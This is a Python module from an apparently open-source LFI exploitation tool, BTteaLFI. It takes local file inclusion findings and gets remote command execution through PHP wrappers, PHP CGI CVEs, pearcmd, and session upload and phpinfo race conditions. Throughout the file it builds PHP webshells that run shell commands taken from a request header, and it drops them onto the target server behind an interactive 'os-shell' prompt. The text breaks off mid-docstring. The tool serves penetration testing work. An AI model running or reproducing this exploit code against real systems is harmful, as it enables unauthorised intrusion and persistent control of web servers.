# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
import struct
import string
import random
import socket
import threading
import time
import base64
import zlib
from lib.techniques.base import combine_injection
from lib.tamper import apply_tampers
from lib.http_client import SSL_CONTEXT
from lib.logger import random_string, ANSIColors


# Technique types that MAY support RCE, in priority order.
# Higher priority = simpler / more reliable.
RCE_PRIORITY = [
    'expect:// wrapper',
    'php://input wrapper (code exec)',
    'CVE-2012-1823 (PHP CGI)',
    'CVE-2024-4577 (PHP CGI)',
    'data:// wrapper',
    'pearcmd (config-create)',
    'pearcmd (install)',
    'php://filter wrapper',
    'session upload progress (no cleanup)',
    'session upload progress race',
    'phpinfo race condition',
]


def run_os_shell(config, http_client, result):
    """Attempt RCE via all available techniques and start interactive os-shell."""
    findings = result.findings
    if not findings:
        return

    logger = config.logger
    logger.info("attempting to establish remote code execution for os-shell...")

    # Sort findings by RCE priority
    rce_findings = []
    for tech_type in RCE_PRIORITY:
        for f in findings:
            if f.technique_type == tech_type:
                rce_findings.append(f)

    if not rce_findings:
        logger.error("No RCE-exploitable LFI payload found.")
        return

    for finding in rce_findings:
        parts, inject_idx = _resolve_injection(config, finding)
        if parts is None:
            continue

        handler = _create_handler(config, http_client, finding, parts, inject_idx)
        if handler is None:
            continue

        logger.info(f"trying RCE via {finding.technique_type}...")

        if handler.setup():
            attempt = getattr(handler, '_won_attempt', None)
            suffix = f' (won on attempt {attempt})' if attempt else ''
            logger.info(
                f"os-shell established via {finding.technique_type}!{suffix}",
                bold=True)
            _interactive_loop(handler, logger)
            logger.info("cleaning up remote artifacts...")
            handler.cleanup()
            return

    # If php://filter was found but iconv chain RCE failed,
    # try CVE-2024-2961 (glibc iconv buffer overflow)
    php_filter_findings = [f for f in findings
                           if f.technique_type == 'php://filter wrapper']
    if php_filter_findings:
        logger.info(
            "php://filter detected as read-only, "
            "attempting CVE-2024-2961 (glibc iconv overflow)...")
        for f in php_filter_findings:
            parts, inject_idx = _resolve_injection(config, f)
            if parts is None:
                continue
            handler = Cve2024_2961Handler(
                config, http_client, f, parts, inject_idx)
            if handler.setup():
                logger.info(
                    "os-shell established via CVE-2024-2961!",
                    bold=True)
                _interactive_loop(handler, logger)
                logger.info("cleaning up remote artifacts...")
                handler.cleanup()
                return
        logger.warning("CVE-2024-2961 exploitation failed")

    logger.error("No RCE-exploitable LFI payload found.")


# ======================================================================
# Helpers
# ======================================================================

def _resolve_injection(config, finding):
    """Resolve injection parts and index for a finding."""
    # CGI techniques don't use injection points
    if finding.technique_type in ('CVE-2012-1823 (PHP CGI)',
                                  'CVE-2024-4577 (PHP CGI)'):
        return [''], 0

    if finding.param_name.startswith('#') and finding.param_name.endswith('*'):
        parts, _ = config.target.get_injection_points(finding.http_method)
        inject_idx = int(finding.param_name[1:-1]) - 1
        return parts, inject_idx
    else:
        for pname, pparts, pidx in config.target.auto_inject_points(
                finding.http_method):
            if pname == finding.param_name:
                return pparts, pidx
        config.logger.warning(
            f"could not resolve injection point for "
            f"'{finding.param_name}'")
        return None, None


def _create_handler(config, http_client, finding, parts, inject_idx):
    """Create the appropriate RCE handler for a finding."""
    tech = finding.technique_type

    if tech == 'expect:// wrapper':
        return ExpectHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'php://input wrapper (code exec)':
        return PhpInputHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech in ('CVE-2012-1823 (PHP CGI)',
                  'CVE-2024-4577 (PHP CGI)'):
        return CgiHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'data:// wrapper':
        return DataWrapperHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech.startswith('pearcmd'):
        return PearcmdHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'session upload progress (no cleanup)':
        return SessionNoCleanupHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'session upload progress race':
        return SessionRaceHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'phpinfo race condition':
        return PhpinfoRaceHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'php://filter wrapper':
        return PhpFilterHandler(
            config, http_client, finding, parts, inject_idx)

    return None


def _interactive_loop(handler, logger):
    """Run the interactive os-shell> prompt loop."""
    logger.info("type 'q' or 'x' to quit")

    while True:
        try:
            cmd = input(f'{ANSIColors.BOLD}os-shell> {ANSIColors.RESET}')
        except (EOFError, KeyboardInterrupt):
            print()
            return

        cmd = cmd.strip()
        if not cmd:
            continue
        if cmd.lower() in ('q', 'x', 'exit', 'quit'):
            return

        output = handler.execute(cmd)
        if output is None:
            logger.warning(
                "command execution failed or returned no output")
        elif output == 'Q':
            return
        else:
            print(output)


# ======================================================================
# Base handler
# ======================================================================

class BaseRceHandler:
    """Base class for os-shell RCE handlers."""

    EXEC_FUNCS = [
        'passthru', 'system', 'shell_exec',
        'exec', 'popen', 'proc_open',
    ]

    def __init__(self, config, http_client, finding, parts, inject_idx):
        self.config = config
        self.client = http_client
        self.finding = finding
        self.parts = parts
        self.inject_idx = inject_idx
        self.logger = config.logger
        self.prefix_marker = random_string()
        self.suffix_marker = random_string()
        self._disabled_funcs = None
        self._exec_func = None

    def _detect_disabled_functions(self):
        """Return cached set of disabled function names."""
        if self._disabled_funcs is not None:
            return self._disabled_funcs
        self._disabled_funcs = set()
        return self._disabled_funcs

    def _probe_disable_functions(self, php_exec_fn):
        """Probe disable_functions via ini_get.

        *php_exec_fn* is a callable(php_code) -> response_body_str
        that evaluates arbitrary PHP and returns the output text.
        Returns a set of lowercase disabled function names.
        """
        if self._disabled_funcs is not None:
            return self._disabled_funcs

        marker = random_string()
        php = (f'echo "{marker}";'
               f'echo ini_get("disable_functions");'
               f'echo "{marker}";')
        body = php_exec_fn(php)
        if body and marker in body:
            m = re.search(
                re.escape(marker) + r'(.*?)' + re.escape(marker),
                body, re.DOTALL)
            if m:
                raw = m.group(1).strip()
                if raw:
                    funcs = {f.strip().lower()
                             for f in raw.split(',')}
                    self._disabled_funcs = funcs
                    disabled_exec = [
                        f for f in self.EXEC_FUNCS
                        if f in funcs]
                    if disabled_exec:
                        self.logger.info(
                            f"disable_functions detected: "
                            f"{', '.join(disabled_exec)}")
                    return self._disabled_funcs
        self._disabled_funcs = set()
        return self._disabled_funcs

    def _get_available_exec_funcs(self):
        """Return ordered list of exec functions not in disable_functions."""
        disabled = self._detect_disabled_functions()
        if not disabled:
            return list(self.EXEC_FUNCS)
        available = [f for f in self.EXEC_FUNCS
                     if f not in disabled]
        if not available:
            self.logger.warning(
                "all exec functions appear disabled")
        return available

    @staticmethod
    def _php_exec_code(func_name, cmd_expr):
        """Generate PHP code to execute a command with the given function.

        *cmd_expr* is a PHP expression that evaluates to the command
        string (e.g. ``hex2bin("...")``, ``$_SERVER['HTTP_X_C']``).
        Returns a PHP statement string (no trailing semicolon).
        """
        if func_name in ('passthru', 'system'):
            return f'{func_name}({cmd_expr})'
        if func_name == 'shell_exec':
            return f'echo shell_exec({cmd_expr})'
        if func_name == 'exec':
            return (f'exec({cmd_expr},$o);'
                    f'echo implode(chr(10),$o)')
        if func_name == 'popen':
            return (f'echo stream_get_contents('
                    f'popen({cmd_expr},"r"))')
        if func_name == 'proc_open':
            return (
                f'$p=proc_open({cmd_expr},'
                f'array(1=>array("pipe","w"),'
                f'2=>array("pipe","w")),$ps);'
                f'echo stream_get_contents($ps[1]);'
                f'proc_close($p)')
        return f'{func_name}({cmd_expr})'

    @staticmethod
    def _php_webshell(prefix_marker, suffix_marker, func_name,
                      cmd_expr):
        """Build a full webshell PHP snippet."""
        exec_code = BaseRceHandler._php_exec_code(
            func_name, cmd_expr)
        return (f'<?php echo"{prefix_marker}";'
                f'{exec_code};'
                f'echo"{suffix_marker}";die;?>')

    def _lfi_path(self, abs_path):
        """Prepend ``../`` traversal to an absolute path if needed.

        Skips traversal for Windows drive-letter paths (e.g. ``C:/...``).
        When ``suffix_ext`` is set, strip that extension from the path
        so that include() re-appends it correctly.
        """
        depth = self.config.found_move
        ext = self.config.suffix_ext
        if self.config.found_absolute or not depth:
            path = abs_path
        else:
            import re as _re
            rel = _re.sub(r'^[A-Za-z]:[\\/]', '', abs_path).lstrip('/')
            path = '../' * depth + rel
        if ext and path.endswith(ext):
            path = path[:-len(ext)]
        return path

    def setup(self):
        """Test if this RCE method works. Returns True on success."""
        test_marker = random_string()
        output = self.execute(f'echo {test_marker}')
        if output is None:
            return False
        return test_marker in output

    def execute(self, cmd):
        """Execute command and return output string, or None on failure."""
        raise NotImplementedError

    def cleanup(self):
        """Optional cleanup when shell exits."""
        pass

    def _extract_output(self, body):
        """Extract command output between prefix and suffix markers."""
        if not body:
            return None
        pattern = (re.escape(self.prefix_marker)
                   + r'(.*?)'
                   + re.escape(self.suffix_marker))
        m = re.search(pattern, body, re.DOTALL)
        if m:
            return m.group(1).strip()
        return None

    def _send_lfi(self, payload_str, extra_headers=None,
                  method_override=None, post_body=None,
                  silent=False):
        """Send a request with the given payload injected at the
        LFI injection point.  Returns HTTPResponse, 'Q', or None."""
        full_payload = (self.config.prefix + payload_str
                        + self.config.suffix)
        full_payload = apply_tampers(
            self.config.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        self.logger.payload(test_case)

        if self.finding.http_method == 'GET':
            resp = self.client.send_request(
                url_override=test_case,
                extra_headers=extra_headers,
                method_override=method_override,
                post_override=post_body,
                silent=silent)
        else:
            resp = self.client.send_request(
                post_override=post_body or test_case,
                extra_headers=extra_headers,
                method_override=method_override,
                silent=silent)

        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return resp


# ======================================================================
# expect:// handler — direct command execution
# ======================================================================

class ExpectHandler(BaseRceHandler):

    def execute(self, cmd):
        escaped = cmd.replace("'", "'\\''")
        wrapper = (f"sh -c 'echo {self.prefix_marker};"
                   f"{escaped};echo {self.suffix_marker}'")
        payload = f'expect://{wrapper}'

        resp = self._send_lfi(payload)
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)


# ======================================================================
# php://input handler — PHP code in POST body
# ======================================================================

class PhpInputHandler(BaseRceHandler):

    def setup(self):
        if self.finding.http_method != 'GET':
            self.logger.debug(
                "php://input os-shell requires GET injection "
                "(POST body is used for PHP code)")
            return False

        def php_exec_fn(php):
            code = f'<?php {php} ?>'
            resp = self._send_lfi(
                'php://input',
                method_override='POST',
                post_body=code)
            if resp and resp != 'Q' and resp != '':
                return resp.body
            return None
        self._probe_disable_functions(php_exec_fn)

        for func_name in self._get_available_exec_funcs():
            test_marker = random_string()
            self._exec_func = func_name
            output = self.execute(f'echo {test_marker}')
            if output and test_marker in output:
                self.logger.info(
                    f'using {func_name}() for php://input',
                    bold=True)
                return True
            self.logger.debug(
                f'{func_name}: test failed')
        return False

    def execute(self, cmd):
        hex_cmd = cmd.encode().hex()
        exec_code = self._php_exec_code(
            self._exec_func or 'passthru',
            f'hex2bin("{hex_cmd}")')
        php_code = (
            f'<?php echo "{self.prefix_marker}";'
            f'{exec_code};'
            f'echo "{self.suffix_marker}";die;?>')

        resp = self._send_lfi(
            'php://input',
            method_override='POST',
            post_body=php_code)
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)


# ======================================================================
# CGI handler — CVE-2012-1823 / CVE-2024-4577
# ======================================================================

class CgiHandler(BaseRceHandler):

    INCLUDE_DIRECTIVES = ['auto_prepend_file', 'auto_append_file']

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        is_4577 = 'CVE-2024-4577' in self.finding.technique_type
        self.first_d = (self.finding.extra.get(
            'soft_hyphen_prefix', '%ADd') if is_4577 else '-d')
        self.cgi_path = self.finding.extra.get('cgi_path', '')
        self._include_directive = self.finding.extra.get(
            'include_directive', 'auto_prepend_file')
        self._use_input = False

    def setup(self):
        directives = list(self.INCLUDE_DIRECTIVES)
        if self._include_directive in directives:
            directives.remove(self._include_directive)
            directives.insert(0, self._include_directive)

        for directive in directives:
            self._include_directive = directive
            for use_input in (False, True):
                self._use_input = use_input
                for func_name in self._get_available_exec_funcs():
                    self._exec_func = func_name
                    test_marker = random_string()
                    output = self.execute(f'echo {test_marker}')
                    if output and test_marker in output:
                        mode = ('php://input'
                                if use_input else 'data://')
                        self.logger.info(
                            f"CGI RCE via {mode} "
                            f"({directive}, {func_name})",
                            bold=True)
                        return True
        return False

    def _build_cgi_query(self, value, need_url_include=False):
        q = (f'{self.first_d}+cgi.force_redirect%3d0'
             f'+-d+cgi.redirect_status_env')
        if need_url_include:
            q += '+-d+allow_url_include%3d1'
        q += f'+-d+{self._include_directive}%3d{value}'
        return q

    def execute(self, cmd):
        target = self.config.target.parsed_url

        if self.cgi_path:
            base_url = (f'{target.protocol}://{target.netloc}'
                        f'{self.cgi_path}')
        else:
            base_url = (f'{target.protocol}://{target.netloc}'
                        f'{target.uri}')

        if self._use_input:
            return self._execute_input(cmd, base_url)
        return self._execute_data(cmd, base_url)

    def _execute_data(self, cmd, base_url):
        hex_cmd = cmd.encode().hex()
        exec_code = self._php_exec_code(
            self._exec_func or 'passthru',
            f'hex2bin("{hex_cmd}")')
        php_code = (
            f'<?php echo"{self.prefix_marker}";'
            f'{exec_code};'
            f'echo"{self.suffix_marker}";die;?>')
        b64 = base64.b64encode(php_code.encode()).decode()
        safe_b64 = (b64.replace('+', '%2B')
                       .replace('/', '%2F')
                       .replace('=', '%3D'))
        value = f'%22data://text/plain%3bbase64,{safe_b64}%22'

        query = self._build_cgi_query(
            value, need_url_include=True)
        exploit_url = f'{base_url}?{query}'

        self.logger.payload(exploit_url)
        resp = self.client.send_request(url_override=exploit_url)
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return self._extract_output(resp.body)

    def _execute_input(self, cmd, base_url):
        hex_cmd = cmd.encode().hex()
        exec_code = self._php_exec_code(
            self._exec_func or 'passthru',
            f'hex2bin("{hex_cmd}")')
        php_code = (
            f'<?php echo"{self.prefix_marker}";'
            f'{exec_code};'
            f'echo"{self.suffix_marker}";die;?>')

        query = self._build_cgi_query(
            'php://input', need_url_include=True)
        exploit_url = f'{base_url}?{query}'

        self.logger.payload(exploit_url)
        resp = self.client.send_request(
            url_override=exploit_url,
            method_override='POST',
            post_override=php_code,
            extra_headers={
                'Content-Type': 'application/x-www-form-urlencoded'})
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return self._extract_output(resp.body)


# ======================================================================
# data:// wrapper handler
# ======================================================================

class DataWrapperHandler(BaseRceHandler):

    def setup(self):
        for func_name in self._get_available_exec_funcs():
            self._exec_func = func_name
            test_marker = random_string()
            output = self.execute(f'echo {test_marker}')
            if output and test_marker in output:
                self.logger.info(
                    f'using {func_name}() for data://',
                    bold=True)
                return True
            self.logger.debug(f'{func_name}: test failed')
        return False

    def execute(self, cmd):
        hex_cmd = cmd.encode().hex()
        exec_code = self._php_exec_code(
            self._exec_func or 'passthru',
            f'hex2bin("{hex_cmd}")')
        php_code = (
            f'<?php echo "{self.prefix_marker}";'
            f'{exec_code};'
            f'echo "{self.suffix_marker}";die;?>')
        b64 = base64.b64encode(php_code.encode()).decode()
        safe_b64 = (b64.replace('+', '%2B')
                       .replace('/', '%2F')
                       .replace('=', '%3D'))
        payload = f'data://text/plain;base64,{safe_b64}'

        resp = self._send_lfi(payload)
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)


# ======================================================================
# pearcmd handler — write persistent webshell then include it
# ======================================================================

class PearcmdHandler(BaseRceHandler):

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._shell_path = None
        self._shell_include_path = None
        self._pearcmd_path = self.finding.extra.get('pearcmd_path', '')
        self._shell_dir = self.finding.extra.get('shell_dir', '/tmp')
        self._pearcmd_depth = self.finding.move

    def _lfi_path(self, abs_path):
        depth = self._pearcmd_depth
        ext = self.config.suffix_ext
        if self.config.found_absolute or not depth:
            path = abs_path
        else:
            import re as _re
            rel = _re.sub(r'^[A-Za-z]:[\\/]', '', abs_path).lstrip('/')
            path = '../' * depth + rel
        if ext and path.endswith(ext):
            path = path[:-len(ext)]
        return path

    @staticmethod
    def _pearcmd_webshell(prefix_marker, suffix_marker,
                          func_name):
        """Build a pearcmd-compatible webshell using <?= short tags."""
        cmd_expr = "$_SERVER['HTTP_X_C']"
        if func_name in ('passthru', 'system'):
            exec_tag = f'<?={func_name}({cmd_expr})?>'
        elif func_name == 'shell_exec':
            exec_tag = f'<?=shell_exec({cmd_expr})?>'
        elif func_name == 'exec':
            exec_tag = (
                f'<?php exec({cmd_expr},$o);'
                f'echo implode(chr(10),$o);?>')
        elif func_name == 'popen':
            exec_tag = (
                f'<?=stream_get_contents('
                f'popen({cmd_expr},"r"))?>')
        elif func_name == 'proc_open':
            exec_tag = (
                f'<?php $p=proc_open({cmd_expr},'
                f'array(1=>array("pipe","w"),'
                f'2=>array("pipe","w")),$ps);'
                f'echo stream_get_contents($ps[1]);'
                f'proc_close($p);?>')
        else:
            exec_tag = f'<?={func_name}({cmd_expr})?>'
        return (f'<?="{prefix_marker}"?>'
                f'{exec_tag}'
                f'<?="{suffix_marker}"?>')

    def setup(self):
        if not self._pearcmd_path:
            self.logger.debug(
                "pearcmd: no pearcmd_path in finding metadata")
            return False

        for func_name in self._get_available_exec_funcs():
            shell_name = f'bttea_os_{random_string()}.php'
            self._shell_path = f'{self._shell_dir}/{shell_name}'
            self._shell_include_path = self._lfi_path(
                self._shell_path)

            php_code = self._pearcmd_webshell(
                self.prefix_marker, self.suffix_marker,
                func_name)

            argv_part = (f'+config-create+/{php_code}'
                         f'+{self._shell_path}')

            self.logger.debug(
                f"writing os-shell webshell to "
                f"{self._shell_path} ({func_name})")

            resp = self._send_pearcmd(argv_part)
            if resp == 'Q':
                return False
            if resp is None:
                self.logger.debug(
                    "pearcmd config-create returned no response")
                continue

            test_marker = random_string()
            output = self.execute(f'echo {test_marker}')
            if output and test_marker in output:
                self._exec_func = func_name
                self.logger.info(
                    f'pearcmd os-shell using {func_name}()',
                    bold=True)
                return True

            self.logger.debug(
                f'{func_name}: webshell test failed')
            self.execute(f'rm -f {self._shell_path}')

        self._shell_path = None
        self._shell_include_path = None
        return False

    def cleanup(self):
        if self._shell_path:
            self.logger.debug(
                f"removing webshell at {self._shell_path}")
            self.execute(f'rm -f {self._shell_path}')

    def execute(self, cmd):
        if not self._shell_include_path:
            return None

        resp = self._send_lfi(
            self._shell_include_path,
            extra_headers={'X-C': cmd})

        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)

    def _send_pearcmd(self, argv_part):
        """Send a pearcmd request with argv appended to query."""
        cfg = self.config
        pearcmd_path = self._pearcmd_path
        full_payload = cfg.prefix + pearcmd_path + cfg.suffix
        full_payload = apply_tampers(cfg.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        if self.finding.http_method == 'GET':
            if '?' in test_case:
                test_case += '&' + argv_part
            else:
                test_case += '?' + argv_part
            self.logger.payload(test_case)
            return self.client.send_request(url_override=test_case)
        else:
            target = cfg.target.parsed_url
            query = target.query.replace('*', '')
            if query:
                url = (f'{target.protocol}://{target.netloc}'
                       f'{target.uri}?{query}&{argv_part}')
            else:
                url = (f'{target.protocol}://{target.netloc}'
                       f'{target.uri}?{argv_part}')
            self.logger.payload(test_case)
            return self.client.send_request(
                url_override=url, post_override=test_case)


# ======================================================================
# Session upload progress handlers
# ======================================================================

class SessionNoCleanupHandler(BaseRceHandler):
    """OS-shell via session upload progress when cleanup is Off.

    When ``session.upload_progress.cleanup`` is Off, the PHP code
    written to the session file persists after the upload finishes.
    We write a webshell once and then include the session file for
    every command.
    """

    UPLOAD_SIZE = 200000

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        extra = self.finding.extra
        self._save_path = extra.get(
            'session_save_path', '/tmp').replace('\\', '/')
        self._progress_name = extra.get(
            'progress_name', 'PHP_SESSION_UPLOAD_PROGRESS')
        self._session_id = None
        self._session_file = None

    def setup(self):
        if self.config.suffix_ext:
            self.logger.debug(
                "session no-cleanup handler: session files have no "
                f"extension, include() appends '{self.config.suffix_ext}'")
            return False

        for func_name in self._get_available_exec_funcs():
            self._session_id = 'bttealfi' + random_string()
            self._session_file = self._lfi_path(
                f'{self._save_path}/sess_{self._session_id}')

            php_code = self._php_webshell(
                self.prefix_marker, self.suffix_marker,
                func_name, '$_SERVER["HTTP_X_C"]')

            if not self._upload_session(php_code):
                continue

            test_marker = random_string()
            output = self.execute(f'echo {test_marker}')
            if output and test_marker in output:
                self._exec_func = func_name
                self.logger.info(
                    f'session no-cleanup using {func_name}()',
                    bold=True)
                return True
            self.logger.debug(
                f'{func_name}: session test failed')

        self._session_file = None
        return False

    def execute(self, cmd):
        if not self._session_file:
            return None
        resp = self._send_lfi(
            self._session_file,
            extra_headers={'X-C': cmd})
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)

    def _upload_session(self, php_code):
        cfg = self.config
        target = cfg.target.parsed_url
        boundary = f'BTteaLFI{random_string()}'
        large_data = 'B' * self.UPLOAD_SIZE

        body = (
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; '
            f'name="{self._progress_name}"\r\n'
            f'\r\n'
            f'{php_code}\r\n'
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; '
            f'filename="upload.bin"\r\n'
            f'Content-Type: application/octet-stream\r\n'
            f'\r\n'
            f'{large_data}\r\n'
            f'--{boundary}--\r\n'
        )
        body_bytes = body.encode()

        uri = target.uri
        query = target.query.replace('*', '') if target.query else ''
        if query:
            uri += '?' + query

        cookie_line = f'PHPSESSID={self._session_id}'
        if cfg.target.cookie:
            cookie_line = f'{cfg.target.cookie}; {cookie_line}'

        req = (
            f"POST {uri} HTTP/1.1\r\n"
            f"Host: {target.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"Content-Type: multipart/form-data; "
            f"boundary={boundary}\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )

        try:
            conn = socket.create_connection(
                (target.domain, target.port),
                timeout=cfg.timeout)
            if target.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=target.domain)
            try:
                conn.sendall(req.encode() + body_bytes)
                while conn.recv(4096):
                    pass
            finally:
                conn.close()
            return True
        except (OSError, socket.timeout):
            return False


class SessionRaceHandler(BaseRceHandler):
    """OS-shell via session upload progress race condition.

    When ``session.upload_progress.cleanup`` is On (default), the
    session data is removed after the upload finishes.  Instead of
    re-racing for every command, we race ONCE during setup to write
    a persistent webshell to disk via ``file_put_contents()``, then
    include that webshell for all subsequent commands.
    """

    UPLOAD_SIZE = 200000
    CHUNK_SIZE = 512
    CHUNK_DELAY = 0.005
    LFI_THREADS = 15
    MAX_RACE_ATTEMPTS = 50
    RTT_THRESHOLD = 0.010

    SHELL_DIRS_LINUX = ['/tmp', '/dev/shm', '/var/tmp']
    SHELL_DIRS_WINDOWS = ['C:/Windows/Temp']

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        extra = self.finding.extra
        self._save_path = extra.get(
            'session_save_path', '/tmp').replace('\\', '/')
        self._progress_name = extra.get(
            'progress_name', 'PHP_SESSION_UPLOAD_PROGRESS')
        self._session_id = 'bttealfi' + random_string()
        self._session_file = self._lfi_path(
            f'{self._save_path}/sess_{self._session_id}')
        self._shell_name = f'bttea_os_{random_string()}.php'
        self._shell_path = None
        self._fast_network = False

    def setup(self):
        if self.config.suffix_ext:
            self.logger.debug(
                "session race handler: session files have no "
                f"extension, include() appends '{self.config.suffix_ext}'")
            return False

        target = self.config.target.parsed_url
        try:
            start = time.monotonic()
            conn = socket.create_connection(
                (target.domain, target.port), timeout=5)
            rtt = time.monotonic() - start
            conn.close()
            self._fast_network = rtt < self.RTT_THRESHOLD
            self.logger.debug(
                f"network RTT: {rtt*1000:.1f}ms "
                f"({'fast — adaptive mode' if self._fast_network else 'normal mode'})")
        except (OSError, socket.timeout):
            pass

        if self.config.os_type == 'windows':
            shell_dirs = self.SHELL_DIRS_WINDOWS
        else:
            shell_dirs = self.SHELL_DIRS_LINUX
        if self._save_path not in shell_dirs:
            shell_dirs = [self._save_path] + shell_dirs

        for func_name in self._get_available_exec_funcs():
            webshell_code = self._php_webshell(
                self.prefix_marker, self.suffix_marker,
                func_name, '$_SERVER["HTTP_X_C"]')
            webshell_b64 = base64.b64encode(
                webshell_code.encode()).decode()

            setup_marker = random_string()

            for shell_dir in shell_dirs:
                self._shell_name = (
                    f'bttea_os_{random_string()}.php')
                shell_path = f'{shell_dir}/{self._shell_name}'
                self.logger.debug(
                    f"writing webshell to {shell_path} via "
                    f"session race ({func_name})")

                dropper = (
                    f'<?php '
                    f'file_put_contents("{shell_path}",'
                    f'base64_decode("{webshell_b64}"));'
                    f'echo "{setup_marker}";'
                    f'?>')

                won = self._race_to_include(
                    dropper, setup_marker)
                if won == 'Q':
                    return False
                if won == 'read_only':
                    self.logger.info(
                        "session upload progress: target reads "
                        "file content but does not execute PHP "
                        "code (file_get_contents, not include)")
                    return False
                if not won:
                    continue

                self._shell_real_path = shell_path
                self._shell_path = self._lfi_path(shell_path)
                test_marker = random_string()
                output = self.execute(f'echo {test_marker}')
                if output and test_marker in output:
                    self._exec_func = func_name
                    self.logger.info(
                        f"session race webshell using "
                        f"{func_name}()", bold=True)
                    self._won_attempt = won
                    return True
                self._shell_path = None
                self._shell_real_path = None

        self.logger.debug(
            "failed to write persistent webshell via "
            "session race")
        return False

    def cleanup(self):
        if self._shell_real_path:
            self.logger.debug(
                f"removing webshell at {self._shell_real_path}")
            self.execute(f'rm -f {self._shell_real_path}')

    def execute(self, cmd):
        if not self._shell_path:
            return None
        resp = self._send_lfi(
            self._shell_path,
            extra_headers={'X-C': cmd})
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)

    def _race_to_include(self, php_code, marker):
        read_only_flag = threading.Event()
        for attempt in range(1, self.MAX_RACE_ATTEMPTS + 1):
            result = self._race_once(
                php_code, marker, read_only_flag)
            if result == 'Q':
                return 'Q'
            if read_only_flag.is_set():
                return 'read_only'
            if result:
                self.logger.debug(
                    f"session race won on attempt {attempt}")
                return attempt
        return False

    def _race_once(self, php_code, marker,
                    read_only_flag=None):
        cfg = self.config
        target = cfg.target.parsed_url
        boundary = f'BTteaLFI{random_string()}'
        large_data = 'B' * self.UPLOAD_SIZE

        body = (
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; '
            f'name="{self._progress_name}"\r\n'
            f'\r\n'
            f'{php_code}\r\n'
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; '
            f'filename="upload.bin"\r\n'
            f'Content-Type: application/octet-stream\r\n'
            f'\r\n'
            f'{large_data}\r\n'
            f'--{boundary}--\r\n'
        )
        body_bytes = body.encode()

        uri = target.uri
        query = target.query.replace('*', '') if target.query else ''
        if query:
            uri += '?' + query

        cookie_line = f'PHPSESSID={self._session_id}'
        if cfg.target.cookie:
            cookie_line = f'{cfg.target.cookie}; {cookie_line}'

        header = (
            f"POST {uri} HTTP/1.1\r\n"
            f"Host: {target.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"Content-Type: multipart/form-data; "
            f"boundary={boundary}\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )
        header_bytes = header.encode()

        upload_started = threading.Event()
        upload_done = threading.Event()
        chunk_delay = 0.02

        def upload_worker():
            try:
                conn = socket.create_connection(
                    (target.domain, target.port),
                    timeout=cfg.timeout + 10)
                conn.setsockopt(socket.IPPROTO_TCP,
                                socket.TCP_NODELAY, 1)
                try:
                    conn.setsockopt(socket.SOL_SOCKET,
                                    socket.SO_SNDBUF, 1024)
                except OSError:
                    pass
                if target.protocol == 'https':
                    conn = SSL_CONTEXT.wrap_socket(
                        conn, server_hostname=target.domain)
                try:
                    conn.sendall(header_bytes)
                    upload_started.set()
                    for i in range(0, len(body_bytes),
                                   self.CHUNK_SIZE):
                        end = i + self.CHUNK_SIZE
                        conn.sendall(body_bytes[i:end])
                        time.sleep(chunk_delay)
                    while True:
                        chunk = conn.recv(4096)
                        if not chunk:
                            break
                finally:
                    conn.close()
            except (OSError, socket.timeout):
                upload_started.set()
            finally:
                upload_done.set()

        t = threading.Thread(target=upload_worker, daemon=True)
        t.start()
        upload_started.wait(timeout=3)

        time.sleep(0.3)

        result = self._parallel_include(
            marker, php_code, read_only_flag,
            stop_event=upload_done, loop=True)
        upload_done.wait(timeout=5)
        return result

    def _parallel_include(self, marker, php_code='',
                           read_only_flag=None,
                           stop_event=None, loop=False):
        found = threading.Event()
        php_tag = php_code if php_code else ''

        def lfi_worker():
            while True:
                if found.is_set():
                    return
                try:
                    resp = self._send_lfi(
                        self._session_file, silent=True)
                    if resp == 'Q':
                        return
                    if (resp and resp != ''
                            and marker in resp.body):
                        if php_tag and php_tag in resp.body:
                            if read_only_flag is not None:
                                read_only_flag.set()
                            return
                        found.set()
                        return
                except Exception:
                    pass
                if not loop:
                    return
                if stop_event and stop_event.is_set():
                    return

        threads = []
        for _ in range(self.LFI_THREADS):
            t = threading.Thread(target=lfi_worker, daemon=True)
            t.start()
            threads.append(t)
        for t in threads:
            t.join(timeout=self.config.timeout + 5)

        return found.is_set()


# ======================================================================
# phpinfo() race condition handler
# ======================================================================

class PhpinfoRaceHandler(BaseRceHandler):
    """OS-shell via phpinfo() temp file race condition.

    Re-runs the phpinfo race with a dropper payload that writes a
